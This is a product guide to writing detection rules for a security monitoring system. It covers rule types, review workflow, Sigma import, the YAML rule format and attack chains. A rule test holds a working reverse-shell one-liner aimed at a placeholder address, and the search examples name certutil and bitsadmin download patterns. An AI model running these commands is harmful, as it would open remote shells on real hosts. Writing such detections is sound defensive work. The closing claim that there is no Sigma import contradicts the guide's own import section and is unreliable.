# Detection rule guide

- [How rules run](#how-rules-run)
- [Choose the kind](#choose-the-kind)
- [Write a rule in the console](#write-a-rule-in-the-console)
- [Good rules](#good-rules)
- [Add a rule to the library](#add-a-rule-to-the-library)
- [From alerts to attack chains](#from-alerts-to-attack-chains)
- [Limits](#limits)

All included rules are in the [rule catalog](DETECTION_RULE_CATALOG.md).

## How rules run

The detector evaluates every enabled rule once a minute (`DETECTION_INTERVAL_SECONDS`). It reads what is new, plus the
time window of the rule, so a burst that crosses a minute is still found. Rules see logs of all sources in one format, so
one rule can join a firewall, a server and a cloud service.

**Late logs.** Cloud logs arrive minutes late, and a collector sends hours of logs after an outage. The detector notices
events that were stored since its last run, and looks at their time again, up to `DETECTION_BACKFILL_HOURS` (24) back.
Alerts are not raised twice.

**The past.** "Test on the last 24 hours" runs a rule over old events. New indicators are
[searched in the last 30 days](THREAT_INTELLIGENCE_GUIDE.md#what-happens-with-an-indicator).

A log source that stops raises "Log source stopped", if you set a time for it under Log sources.

## Urgent rules

Rules run once a minute. **How often: urgent** makes one run every `DETECTION_URGENT_SECONDS`, 10 as delivered. It is the
same rule with the same position and the same alerts, and the minutely run still looks for late events. Use it for a
handful of rules where a minute matters: each run is a query. **Detections → Delay** shows the measured time from the
event to the collector, to the alert and to the receiver of the message, as median, 95th and 99th percentile with the
number of measurements. The first stage depends on the clock and the habits of the source.

## Choose the kind

| Kind | Finds | Example |
|---|---|---|
| **Threshold** | A count, a number of different values, or a sum, for each group within a time. With 1 as the number, it is a signature. | `action:logon outcome:failure`, 10 events for each `src_ip` in 5 minutes |
| **Sequence** | Two to five steps in order, for the same value, from any source | `action:account_created` by `target_user`, then `action:logon` by `user` |
| **First seen** | A value that is new compared with the days before | `src_country` for each `user`, compared with 14 days |
| **Something is missing** | An event without the one that has to come before or after it | A VPN sign-in without a second factor in the 10 minutes before; a new account that nobody uses for a day |
| **Behavior** | What is unusual for this user, host or address | [Not a rule, but a model](AI_ENGINE_DOCUMENTATION.md#behavior-analysis) |

```mermaid
flowchart TB
    q{"What gives the attack away?"}
    q -- "one event that never should happen" --> sig["Threshold, number 1"]
    q -- "too many of something" --> count["Threshold: count"]
    q -- "many different targets" --> distinct["Threshold: different values"]
    q -- "too much data" --> sum["Threshold: sum"]
    q -- "steps in order" --> seq["Sequence"]
    q -- "something new" --> first["First seen"]
    q -- "a step that did not happen" --> absent["Something is missing"]
    q -- "unusual for this person" --> behavior["Behavior, no rule needed"]
```

## Write a rule in the console

Under Detections, New rule. **Test on the last 24 hours** shows what it would have found, without raising alerts. Every
change is kept as a version, with its author.

The searches use the [language of the log search](ANALYST_GUIDE.md#search). Exclude known activity with a minus:

```
action:connection_denied -src_ip:10.0.0.7 -host:scanner*
```

- **New alert after quiet minutes.** More events of the same group are added to the open alert, until it has been quiet
  for this long. Then the next event starts a new alert.
- **Closed alerts stay closed.** If the activity goes on, a new alert is raised for the new events.
- A rule can create at most 50 alerts in one run. If more groups match, the newest 50 are used, and the rule shows
  "Problem" in the list.
- The included rules are a start. Change their numbers to fit your network: a monitoring server that scans ports, or a
  backup to the cloud, will raise alerts until you exclude it. A changed or deleted rule stays as you left it after an
  upgrade.

**In words.** The console shows each rule as a sentence, and the fields that it needs. If one of these fields is always
empty in your logs, the rule cannot fire. Compare it with a search such as `source_type:windows -command_line:*`.

**Alternatives of several terms** stand in brackets, with a space around each bracket and OR:

```
action:process_start ( process:certutil.exe command_line:*urlcache* OR process:bitsadmin.exe )
action:logon NOT ( user:svc-scan host:scanner01 )
```

## What a rule can see now

**ATT&CK coverage** shows more than which techniques have a rule:

| State | Meaning |
|---|---|
| Live | A rule is on, runs, and gets events with the fields that it needs |
| Weak | Events arrive, but a field is missing or was lost |
| Not running | It reports an error or has not run in time |
| No logs | No event of the last day can match |
| Off, No rule | |

Click a technique to see each rule, what it reads, which sources feed it, and what is missing.

## Change a rule with a second pair of eyes

**Let another person decide** in the editor makes a proposal instead of a change. Under **Detections → Proposals**, a reviewer sees
both versions on the same events of the last week or month: what stays, what would be new, what would be gone, and
which alerts that people confirmed as real would be missed. Approving such a change needs an extra word.

1. **Try for 7 days without alerts** runs the proposed rule and only writes its matches down.
2. **Approve and turn on** needs another person than the author.
3. **Take back** restores exactly the rule from before. The history keeps every version.

**Exceptions** leave events out of one rule. Each has a reason, an owner and a last day.

**From harmless alerts.** When at least three alerts of a rule were closed as false positives within 30 days and share a
user, computer or address, OriSOC proposes a narrow exception for 90 days, with the alerts, other explanations, and the
same comparison. It changes nothing by itself. Results such as "not enough to decide" are no reason for a proposal.

## Import Sigma rules

**Detections → Proposals → Import Sigma rules** shows first what each rule would become. Then it makes proposals, which nobody but a
reviewer can turn on. The original text, author, license, revision and a hash stay with the rule. The same file twice is
one rule, and a newer revision is a proposed change to it that keeps your name, exceptions and state.

| Part | Supported | Not supported: the rule stays a candidate with the reason |
|---|---|---|
| Log source | Process, network, DNS, file, registry, image, web, proxy, firewall, sign-in and antivirus categories; Windows, Linux, AWS, Google Cloud, Azure, Microsoft 365, Okta, GitHub, Kubernetes | Every other category, product or service |
| Fields | About 50 names have a field here. Others are read from the original record, with a warning. | The path of a parent process, an account with its domain |
| Modifiers | contains, startswith, endswith, all, windash, cidr, exists, gt, gte, lt, lte | re, base64, base64offset, wide, cased, expand, fieldref |
| Values | Text, numbers, lists, null, `*` | `?` for one character |
| Condition | and, or, not, brackets, `1 of`, `all of`, `them` | Counting with a pipe, timeframe, correlation, several conditions |

Look at the warnings: a field that your sources do not send makes a rule that never fires. The coverage page says so
after it was turned on.

## Good rules

| Question | Why |
|---|---|
| What would an attacker have to change to avoid it? | A rule on the name of a tool is avoided by renaming the tool. A rule on what the tool does is not. |
| Who does this without bad intent? | Name them in the false positives, and exclude them |
| What does the analyst do first? | If you cannot say it, the alert will be ignored |
| How many alerts would it have raised last week? | Test it. More than a few a day are too many for most rules. |
| Is the severity about the damage, or about how sure you are? | Severity is the damage. Confidence says how sure. |

## Add a rule to the library

The library is in `rules/*.yml`, one file per topic. A rule has everything that an analyst needs, and tests:

```yaml
- id: ORI-ENDP-010
  name: Reverse shell on Linux
  severity: critical
  confidence: 80
  mitre: [T1059.004]
  sources: [linux]
  description: A command line that connects a shell to a network address.
  false_positives: Almost none. Some administrators test network connections this way.
  investigation: Look at the parent process, and at who signed in to the host before.
  response: Isolate the host, then look for a way to stay, such as cron jobs and SSH keys.
  logic:
    type: threshold            # or sequence, first_seen, absence
    query: action:process_start command_line:"*/dev/tcp/*"
    group_by: [host, user]
    threshold: 1
    window_minutes: 5
  tests:
    fires:
      - [{command_line: bash -i >& /dev/tcp/203.0.113.9/4444 0>&1}]
    quiet:
      - [{command_line: ls -l /dev}]
```

The logic of the other kinds:

```yaml
logic:                         # steps in order, for the same value
  type: sequence
  window_minutes: 30
  steps:
    - {query: 'action:logon outcome:failure', by: src_ip, count: 5}
    - {query: 'action:logon outcome:success', by: src_ip}
---
logic:                         # new compared with the days before
  type: first_seen
  query: 'action:logon outcome:success src_country:*'
  field: src_country
  group_by: user
  history_days: 14
---
logic:                         # something that did not come
  type: absence
  query: 'action:account_created outcome:success'
  by: target_user
  expected: 'action:logon outcome:success'
  expected_by: user            # when the value is in another field there
  direction: after             # or before
  window_minutes: 1440
```

At least one case has to fire and one has to stay quiet. In tests, `repeat`, `every`, `after`, `vary` and `days_ago`
build many events from one line.

```sh
cd backend
python -m app.siem.rulebook             # checks every rule and runs its tests, without a database
python -m app.siem.rulebook coverage    # ATT&CK techniques per tactic
python -m tools.generate_docs           # updates the rule catalog
```

The integration tests run the same cases as real queries in ClickHouse, so both ways agree. Never change the
name of a rule: installations find their own changes by it. Existing installations get new rules at the next start.

## From alerts to attack chains

An alert is one step. **Attack chains** join alerts of the last 48 hours that share an account, a computer or an address,
and put them in the order of ATT&CK tactics:

![An attack chain](images/chain.png)

- A chain needs three different tactics from three different rules, with at most 24 hours between two alerts. Its score
  grows with the number of stages and with the worst alerts.
- A new chain raises one alert of its own, "Attack chain". More alerts are added to it.
- What everybody shares joins nothing: accounts such as `root` and `administrator`, an address that is in very many
  alerts, or an alert with more than five computers.
- An alert that is closed as a false positive leaves the chain.
- The page of a case shows **related cases** with the same accounts, computers, addresses or files.

Good ATT&CK techniques on your own rules make chains better. A rule without a technique is not part of any.

## Limits

- Rules look at stored events once a minute. This is not real-time blocking.
- A rule cannot call another rule, and there is no Sigma import.
- "First seen" compares with at most 90 days and with events that are still stored. In the first days after the
  installation, everything is new.
- "Something is missing" is only as good as the source of the expected event. When that source is silent, the rule fires
  for everybody.
- Rules that need logs you do not have cost time and find nothing. Turn them off.
- The time that a round takes is in the [benchmark](BENCHMARK.md).
